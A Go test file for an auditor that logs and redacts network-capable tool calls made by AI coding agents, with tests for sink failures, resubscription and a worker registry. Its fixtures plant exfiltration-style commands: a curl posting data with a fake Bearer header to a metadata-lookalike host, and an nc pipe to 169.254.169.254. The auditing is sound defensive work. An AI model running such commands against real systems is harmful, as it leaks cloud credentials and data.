// Copyright (C) 2027 Michael Kao
// SPDX-License-Identifier: AGPL-3.0-or-later

package main

import (
	"bytes"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/lenaxia/llmsafespaces/cmd/workspace-agentd/sessionstate"
	abiv1 "github.com/lenaxia/llmsafespaces/pkg/abi/v1"
	"github.com/lenaxia/llmsafespaces/pkg/agent/opencode"
)

type toolNetSink struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (s *toolNetSink) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.Write(p)
}

func (s *toolNetSink) raw() string { s.mu.Lock(); defer s.mu.Unlock(); return s.b.String() }

func (s *toolNetSink) lines(t *testing.T) []map[string]any {
	t.Helper()
	var out []map[string]any
	for _, l := range strings.Split(strings.TrimSpace(s.raw()), "\n") {
		if l == "" {
			continue
		}
		var m map[string]any
		require.NoError(t, json.Unmarshal([]byte(l), &m), l)
		out = append(out, m)
	}
	return out
}

func newToolNetTestAuthority(t *testing.T, parser sessionstate.EventParser) *sessionstate.Authority {
	t.Helper()
	a, err := sessionstate.New(sessionstate.Config{
		PlatformDir: t.TempDir(),
		Parser:      parser,
		Passwords:   []string{"agentd-password"},
	})
	require.NoError(t, err)
	t.Cleanup(func() { _ = a.Close() })
	return a
}

// startTestToolNetAudit runs an auditor on the authority's stream and
// waits until it is subscribed (the subscription's snapshot frame).
func startTestToolNetAudit(t *testing.T, a *sessionstate.Authority, sink interface{ Write([]byte) (int, error) }) *toolNetAuditor {
	t.Helper()
	subscribed := make(chan struct{})
	var once sync.Once
	stream := func(ctx context.Context) (<-chan *abiv1.StreamFrame, func(), error) {
		ch, stop, err := a.Stream(ctx)
		once.Do(func() { close(subscribed) })
		return ch, stop, err
	}
	aud := newToolNetAuditor(stream, sink, func(k string) string {
		if k == "WORKSPACE_ID" {
			return "ws-e845e1d1"
		}
		return ""
	})
	aud.phrase = func(id string) string {
		if id == "ses_oc1" || id == "pi-s1" {
			return "amber-falcon-glides"
		}
		return ""
	}
	aud.task = func(id string) string {
		if id == "ses_oc1" {
			return "tsk-leisure-cyclone-sings"
		}
		return ""
	}
	ctx, cancel := context.WithCancel(context.Background())
	var wg sync.WaitGroup
	aud.start(ctx, &wg)
	t.Cleanup(func() { cancel(); wg.Wait() })
	<-subscribed
	time.Sleep(20 * time.Millisecond) // the snapshot frame is consumed before live events
	return aud
}

// planted in every fixture; none may reach an audit line.
var toolNetSecrets = []string{"SECRETQUERY", "token=", "/private/", "SECRETBODY", "SECRETHEADER", "Bearer", "SECRETPROMPT", "SECRETOUTPUT"}

func assertToolNetRedacted(t *testing.T, raw string) {
	t.Helper()
	for _, s := range toolNetSecrets {
		assert.NotContains(t, raw, s)
	}
}

func ocToolPart(callID, tool, status string, input map[string]any) []byte {
	state := map[string]any{"status": status, "input": input, "time": map[string]any{"start": 1767300000000}}
	switch status {
	case "completed":
		state["output"] = "SECRETOUTPUT"
		state["title"] = "SECRETPROMPT"
		state["metadata"] = map[string]any{}
		state["time"] = map[string]any{"start": 1767300000000, "end": 1767300001000}
	case "error":
		state["error"] = "SECRETOUTPUT"
		state["time"] = map[string]any{"start": 1767300000000, "end": 1767300001000}
	}
	b, _ := json.Marshal(map[string]any{
		"id": "evt_" + callID + status, "type": "message.part.updated",
		"properties": map[string]any{"sessionID": "ses_oc1", "part": map[string]any{
			"id": "prt_" + callID, "sessionID": "ses_oc1", "messageID": "msg_1", "type": "tool",
			"tool": tool, "callID": callID, "state": state,
		}},
	})
	return b
}

// The opencode leg, through the production ABI translator: webfetch,
// bash+curl, an MCP fetch tool; a running part and a re-delivered
// completion are not re-audited; a non-network tool is not audited.
func TestToolNetAudit_Opencode(t *testing.T) {
	a := newToolNetTestAuthority(t, &opencode.ABITranslator{})
	sink := &toolNetSink{}
	startTestToolNetAudit(t, a, sink)

	fetchIn := map[string]any{"url": "https://manhwahub.to/private/ch-1?token=SECRETQUERY", "format": "markdown"}
	a.Ingest(ocToolPart("call_f", "webfetch", "running", fetchIn))
	a.Ingest(ocToolPart("call_f", "webfetch", "completed", fetchIn))
	a.Ingest(ocToolPart("call_f", "webfetch", "completed", fetchIn)) // re-delivered
	a.Ingest(ocToolPart("call_b", "bash", "error", map[string]any{
		"command":     `curl -sS -H "Authorization: Bearer SECRETHEADER" -d 'SECRETBODY' "http://169.254.169.254.rebind.invalid/private/x?token=SECRETQUERY"`, // gitleaks:allow — a planted fake header the redaction test asserts is absent
		"description": "SECRETPROMPT",
	}))
	a.Ingest(ocToolPart("call_m", "fetch_fetch", "completed", map[string]any{"url": "https://docs.example.com/private/"}))
	a.Ingest(ocToolPart("call_r", "read", "completed", map[string]any{"filePath": "/workspace/private/SECRETBODY"}))

	require.Eventually(t, func() bool { return len(sink.lines(t)) == 3 }, 5*time.Second, 10*time.Millisecond, sink.raw())
	time.Sleep(50 * time.Millisecond)
	lines := sink.lines(t)
	require.Len(t, lines, 3, "exactly one line per network-capable call: %s", sink.raw())
	assertToolNetRedacted(t, sink.raw())

	byTool := map[string]map[string]any{}
	for _, l := range lines {
		byTool[l["tool"].(string)] = l
	}
	f := byTool["webfetch"]
	require.NotNil(t, f)
	assert.Equal(t, "agentd.tool_net", f["event"])
	assert.Equal(t, "tool-net", f["stream"])
	assert.Equal(t, "ws-e845e1d1", f["workspace_id"])
	assert.Equal(t, "amber-falcon-glides", f["session"])
	assert.Equal(t, "ses_oc1", f["harness_session_id"])
	assert.Equal(t, "tsk-leisure-cyclone-sings", f["task_id"])
	assert.Equal(t, "manhwahub.to", f["host"])
	assert.Equal(t, float64(443), f["port"])
	assert.Equal(t, "ok", f["result"])
	assert.NotEmpty(t, f["ts_utc"])
	assert.NotEmpty(t, f["ts_pt"])

	b := byTool["bash"]
	require.NotNil(t, b)
	assert.Equal(t, "169.254.169.254.rebind.invalid", b["host"])
	assert.Equal(t, "error", b["result"])
	assert.Equal(t, "shell", b["kind"])

	assert.Equal(t, "docs.example.com", byTool["fetch_fetch"]["host"])
}

// The pi leg, through the production pi record parser: the command
// arrives on tool_execution_start; the terminal tool_execution_end
// (args not repeated) is the audited event.
func TestToolNetAudit_Pi(t *testing.T) {
	a := newToolNetTestAuthority(t, newPiEventParser())
	sink := &toolNetSink{}
	startTestToolNetAudit(t, a, sink)

	args, _ := json.Marshal(map[string]any{"command": "echo SECRETBODY | nc -w 3 169.254.169.254 80"})
	a.Ingest([]byte(`{"type":"tool_execution_start","sessionId":"pi-s1","toolCallId":"call_1","toolName":"bash","args":` + string(args) + `}`))
	a.Ingest([]byte(`{"type":"tool_execution_end","sessionId":"pi-s1","toolCallId":"call_1","toolName":"bash","result":"SECRETOUTPUT","isError":true}`))
	a.Ingest([]byte(`{"type":"tool_execution_start","sessionId":"pi-s1","toolCallId":"call_2","toolName":"bash","args":{"command":"ls /private/"}}`))
	a.Ingest([]byte(`{"type":"tool_execution_end","sessionId":"pi-s1","toolCallId":"call_2","toolName":"bash","result":"x"}`))

	require.Eventually(t, func() bool { return len(sink.lines(t)) == 1 }, 5*time.Second, 10*time.Millisecond, sink.raw())
	time.Sleep(50 * time.Millisecond)
	lines := sink.lines(t)
	require.Len(t, lines, 1, sink.raw())
	assertToolNetRedacted(t, sink.raw())
	l := lines[0]
	assert.Equal(t, "169.254.169.254", l["host"])
	assert.Equal(t, float64(80), l["port"])
	assert.Equal(t, "error", l["result"])
	assert.Equal(t, "amber-falcon-glides", l["session"])
	assert.Equal(t, "pi-s1", l["harness_session_id"])
	assert.Nil(t, l["task_id"], "not a board worker")
}

type stuckSink struct{ release chan struct{} }

func (s stuckSink) Write(p []byte) (int, error) { <-s.release; return len(p), nil }

type brokenSink struct{}

func (brokenSink) Write([]byte) (int, error) { return 0, os.ErrClosed }

// A stuck or failing log sink never reaches the tool call: the harness
// events keep flowing through the authority at full speed and other
// consumers see every one of them.
func TestToolNetAudit_FailingSinkDoesNotAffectToolCalls(t *testing.T) {
	stuck := stuckSink{release: make(chan struct{})}
	for name, sink := range map[string]interface{ Write([]byte) (int, error) }{"stuck": stuck, "broken": brokenSink{}} {
		t.Run(name, func(t *testing.T) {
			a := newToolNetTestAuthority(t, &opencode.ABITranslator{})
			aud := startTestToolNetAudit(t, a, sink)
			if name == "stuck" {
				t.Cleanup(func() { close(stuck.release) }) // LIFO: before the auditor is joined
			}
			ctx, cancel := context.WithCancel(context.Background())
			defer cancel()
			frames, stop, err := a.Stream(ctx)
			require.NoError(t, err)
			defer stop()

			const n = 200 // under the authority stream buffer (256): the sibling reads after the burst
			start := time.Now()
			for i := 0; i < n; i++ {
				id := "call_" + strings.Repeat("x", i%7) + string(rune('a'+i%26)) + time.Duration(i).String()
				a.Ingest(ocToolPart(id, "webfetch", "completed", map[string]any{"url": "https://h" + time.Duration(i).String() + ".example.com/"}))
			}
			assert.Less(t, time.Since(start), 5*time.Second, "ingest must not wait on the audit sink")

			seen := 0
			deadline := time.After(5 * time.Second)
			for seen < n {
				select {
				case f := <-frames:
					if f.GetEvent().GetEvent().GetType() == abiv1.EventType_EVENT_TYPE_PART_END {
						seen++
					}
				case <-deadline:
					t.Fatalf("a sibling consumer saw %d/%d tool events: the audit stalled the fanout", seen, n)
				}
			}
			require.Eventually(t, func() bool {
				st := aud.emitter.Stats()
				return st.SinkErrors+st.QueueDrops+st.RateLimited > 0
			}, 5*time.Second, 10*time.Millisecond)
		})
	}
}

// A slow-consumer drop (the authority cancels a subscriber whose buffers
// overflow) is counted and followed by a resubscribe: tool calls after
// the drop are still audited.
func TestToolNetAudit_ResubscribesAfterFanoutDrop(t *testing.T) {
	a := newToolNetTestAuthority(t, &opencode.ABITranslator{})
	sink := &toolNetSink{}

	release := make(chan struct{})
	resubscribed := make(chan struct{})
	var calls atomic.Int32
	stream := func(ctx context.Context) (<-chan *abiv1.StreamFrame, func(), error) {
		ch, stop, err := a.Stream(ctx)
		if err != nil {
			return ch, stop, err
		}
		if calls.Add(1) > 1 {
			close(resubscribed)
			return ch, stop, nil
		}
		// The first subscription is held undrained until released, so
		// the authority's real backpressure drops it.
		proxy := make(chan *abiv1.StreamFrame)
		go func() {
			defer close(proxy)
			<-release
			for f := range ch {
				proxy <- f
			}
		}()
		return proxy, stop, nil
	}
	aud := newToolNetAuditor(stream, sink, func(string) string { return "ws-e845e1d1" })
	aud.phrase = func(string) string { return "amber-falcon-glides" }
	aud.task = func(string) string { return "" }
	ctx, cancel := context.WithCancel(context.Background())
	var wg sync.WaitGroup
	aud.start(ctx, &wg)
	t.Cleanup(func() { cancel(); wg.Wait() })
	require.Eventually(t, func() bool { return calls.Load() == 1 }, 5*time.Second, 5*time.Millisecond)

	// Overflow both stream buffers (2 x 256) of the held subscription.
	for i := 0; i < 1200; i++ {
		a.Ingest(ocToolPart("call_r"+time.Duration(i).String(), "read", "completed", map[string]any{"filePath": "/workspace/x"}))
	}
	close(release)

	select {
	case <-resubscribed:
	case <-time.After(10 * time.Second):
		t.Fatalf("the auditor never resubscribed after the drop: %+v", aud.streamStats())
	}
	time.Sleep(50 * time.Millisecond) // the new subscription's snapshot frame is consumed first
	a.Ingest(ocToolPart("call_after", "webfetch", "completed", map[string]any{"url": "https://after-drop.example.com/private/?token=SECRETQUERY"}))

	require.Eventually(t, func() bool { return strings.Contains(sink.raw(), "after-drop.example.com") }, 5*time.Second, 10*time.Millisecond,
		"a tool call after the drop must still be audited: %s", sink.raw())
	assertToolNetRedacted(t, sink.raw())
	st := aud.streamStats()
	assert.Equal(t, int64(1), st.StreamDrops)
	assert.Equal(t, int64(2), st.Subscribes)
	assert.Equal(t, int64(0), st.SubscribeErrors)
}

func TestToolNetAuditDisabled(t *testing.T) {
	for _, v := range []string{"off", "false", "0", "OFF", " no "} {
		assert.True(t, toolNetAuditDisabled(v), v)
	}
	for _, v := range []string{"", "on", "true", "1"} {
		assert.False(t, toolNetAuditDisabled(v), v)
	}
	var wg sync.WaitGroup
	assert.Nil(t, startToolNetAudit(context.Background(), &wg, nil, os.Getenv), "no authority, no audit")
}

// The board worker registry carries the task short id from the spawn
// title, across a restart (the JSONL file) and across processes.
func TestBoardWorkerRegistry_TaskFor(t *testing.T) {
	path := filepath.Join(t.TempDir(), "workers")
	r := newBoardWorkerRegistry(path)
	r.recordTask("ses_w1", boardTaskFromWorkerTitle("tsk-leisure-cyclone-sings P1 agentd: log every call"))
	r.recordTask("ses_w2", boardTaskFromWorkerTitle("tsk-amber-falcon-glides review: something"))
	r.record("ses_w3")
	r.recordTask("ses_w4", boardTaskFromWorkerTitle("New chat"))
	assert.Equal(t, "tsk-leisure-cyclone-sings", r.taskFor("ses_w1"))
	assert.Equal(t, "tsk-amber-falcon-glides", r.taskFor("ses_w2"))
	assert.Equal(t, "", r.taskFor("ses_w3"))
	assert.Equal(t, "", r.taskFor("ses_w4"))
	assert.True(t, r.isWorker("ses_w4"))
	assert.Equal(t, "", r.taskFor("ses_unknown"))

	restarted := newBoardWorkerRegistry(path)
	assert.Equal(t, "tsk-leisure-cyclone-sings", restarted.taskFor("ses_w1"))
	assert.True(t, restarted.isWorker("ses_w3"))

	// Another process's append becomes visible on the mtime gate.
	other := newBoardWorkerRegistry(path)
	time.Sleep(10 * time.Millisecond)
	r.recordTask("ses_w5", "tsk-late-comer-arrives")
	assert.Equal(t, "tsk-late-comer-arrives", other.taskFor("ses_w5"))

	assert.Equal(t, "", boardWorkerTaskRef("tsk-bad value"), "a malformed task ref is dropped")
	assert.Equal(t, "23fc1107-7ae5-444c-8722-8e1f174f91ce", boardWorkerTaskRef("23fc1107-7ae5-444c-8722-8e1f174f91ce"))
}
